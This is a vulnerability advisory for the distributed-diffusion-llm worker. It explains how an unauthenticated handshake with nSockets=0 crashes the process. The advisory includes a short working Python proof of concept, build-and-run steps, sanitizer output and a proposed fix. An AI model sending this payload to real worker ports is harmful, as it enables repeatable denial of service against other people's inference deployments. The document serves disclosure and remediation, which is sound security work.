# distributed-diffusion-llm — unauthenticated worker handshake with `nSockets=0` dereferences a NULL `std::vector` slot (CWE-476 / CWE-787)

**Date:** 2026-12-16
**Target:** b4rtaz/distributed-diffusion-llm, `src/nn/nn-network.cpp` (`NnNetwork::serve`), `main` at commit `208a14463dfe7ac9b049269170445d48d67c3884` (2026-11-01)
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Upstream unfixed at time of testing (2026-12-16). No issue, CVE, or GHSA matching this handshake fault found in this repository. Per operator decision, submission is deferred; no issue, MITRE/VulDB request or other public disclosure has been filed. The advisory is retained in the public advisory repository for reference only.

---

## 1. Summary

The worker process of distributed-diffusion-llm listens on `0.0.0.0:9990` by
default and accepts an unauthenticated TCP handshake. The first field is
`nSockets`, a 32-bit unsigned integer read straight from the socket and used
both as a `std::vector` size and, immediately afterwards, as if at least one
element existed:

```cpp
// src/nn/nn-network.cpp:297  NnNetwork::serve()
readSocket(rootSocketFd, &nSockets, sizeof(nSockets));   // attacker-controlled
NnUint nNodes = nSockets - 1;                            // 0xffffffff when 0
readSocket(rootSocketFd, &nodeIndex, sizeof(nodeIndex));

std::vector<NnSocket> sockets(nSockets);                 // size 0 when nSockets == 0
sockets[0].assign(rootSocket.release());                 // :313 -> NULL slot
```

There is no lower bound on `nSockets`. With `nSockets = 0`:

* `nNodes = 0 - 1 = 0xffffffff`;
* `std::vector<NnSocket> sockets(0)` has no elements, so `sockets[0]` is the
  vector's null data pointer;
* `NnSocket::assign()` (`nn-network.cpp:284-288`) dereferences that pointer in
  `assert(this->fd == -1)` (Debug/ASan: NULL read) and then executes
  `this->fd = fd` when `NDEBUG` is defined (Release: NULL write).

A single TCP connection carrying eight bytes is enough to terminate the worker
with SIGSEGV in both Release and Debug/ASan builds.

## 2. Affected component

| Item | Value |
|---|---|
| Product | b4rtaz/distributed-diffusion-llm |
| Component | `src/nn/nn-network.cpp`, `NnNetwork::serve()` (`:297`, `:306-313`), `NnSocket::assign()` (`:284`) |
| Entry point | `runDiffusionGemmaWorker()` → `NnNetwork::serve(args->host, args->port)`, `src/diffusion-gemma-app.cpp:251` |
| Default listener | `0.0.0.0:9990` (`src/diffusion-gemma-app.cpp:95-96`, `--host`/`--port` in `src/ddllm.cpp:80-81`) |
| Authentication | none in the handshake |
| Impact | remote denial of service (worker process termination) |
| CWE | CWE-476 (NULL Pointer Dereference); CWE-787 (Out-of-bounds Write) as the Release-build consequence |
| CVSS v3.1 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5` (High) |

## 3. Root cause

`nSockets` is a wire-format field that the worker treats as trusted. It is used
as the `std::vector` size and then indexed at `sockets[0]` with no check that
`nSockets >= 2` (one root socket plus at least one worker), and `nodeIndex` is
not validated against `nNodes` either.

## 4. Proof of concept

`pocs/poc_worker_nsockets0.py` connects to the worker listener and sends the
two handshake fields as little-endian `uint32_t`:

```python
s = socket.create_connection(("127.0.0.1", 9990), timeout=3)
s.sendall(struct.pack("<II", 0, 0))   # nSockets = 0, nodeIndex = 0
s.close()
```

Build and run (Linux):

```sh
make -j8 ddllm
./ddllm worker --port 9990 &
python3 pocs/poc_worker_nsockets0.py  # worker dies with SIGSEGV (exit -11 / 139)

make clean && DEBUG=1 make -j8 ddllm  # ASan build
python3 pocs/poc_worker_nsockets0.py  # ASan: SEGV on address 0x0, abort
```

Verified results (GCC 13.3, Linux x86-64, commit `208a144`):

* Release `-O3`: worker exit status `139` (SIGSEGV). gdb backtrace in
  `evidence/gdb-nsockets0.txt` shows
  `Program received signal SIGSEGV` in `NnNetwork::serve()` with
  `rbx = rcx = rdx = 0`.
* Debug `-g -fsanitize=address`: abort, `evidence/asan-nsockets0.txt`:

```text
ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000
The signal is caused by a READ memory access.
    #0 NnSocket::assign(int) src/nn/nn-network.cpp:285
    #1 NnNetwork::serve(char const*, int) src/nn/nn-network.cpp:313
    #2 runDiffusionGemmaWorker(DiffusionGemmaCliArgs*) src/diffusion-gemma-app.cpp:251
    #3 main src/ddllm.cpp:325
```

## 5. Impact

An unauthenticated remote attacker who can reach the worker port can terminate
the worker with one 8-byte TCP payload, repeatedly. In a distributed
deployment the root node cannot make progress until the worker is restarted,
so all inference requests sharing that worker are interrupted. No model file,
credentials, or user interaction is required. The write target is a fixed
invalid address (NULL), so this is a deterministic denial of service rather
than a reliable code-execution primitive.

## 6. Fix

Validate the handshake before constructing or indexing any socket array:

```cpp
readSocket(rootSocketFd, &nSockets, sizeof(nSockets));
readSocket(rootSocketFd, &nodeIndex, sizeof(nodeIndex));
if (nSockets < 2 || nodeIndex >= nSockets - 1)
    throw NnConnectionSocketException("invalid worker handshake");

std::vector<NnSocket> sockets(nSockets);
sockets[0].assign(rootSocket.release());
```

Additionally, bound the attacker-supplied `hostLen` in the same handshake
(`nn-network.cpp:319-324`) before `new char[hostLen]`, and require a maximum
length, to avoid unbounded allocation / blocking reads.

## 7. Dedup and disclosure notes

* GitHub issue search in `b4rtaz/distributed-diffusion-llm` for `security`,
  `nSockets`, `crash`, `vulnerability` returned 0 results; no CVE/GHSA record
  for this project was found on 2026-12-16.
* **Relationship to a sibling project:** the same author maintains
  `b4rtaz/distributed-llama`, in which an analogous unauthenticated
  `nSockets=0` worker-handshake crash was reported separately (our seq 35).
  This report concerns a **different product and a different source tree**
  (`distributed-diffusion-llm`, DiffusionGemma runtime, commit `208a144`):
  the affected files are `src/nn/nn-network.cpp` and
  `src/diffusion-gemma-app.cpp` of this repository, the entry point is
  `runDiffusionGemmaWorker()`, and the vulnerable line numbers differ
  (`:313`/`:285` here vs `:438`/`:314` there). It is a distinct affected
  codebase with its own upstream and its own fix, and warrants its own CVE.
* Disclosure status: deferred by operator decision. The PoC and the two
  evidence logs are retained as public references, but no upstream issue or CVE
  request has been submitted.
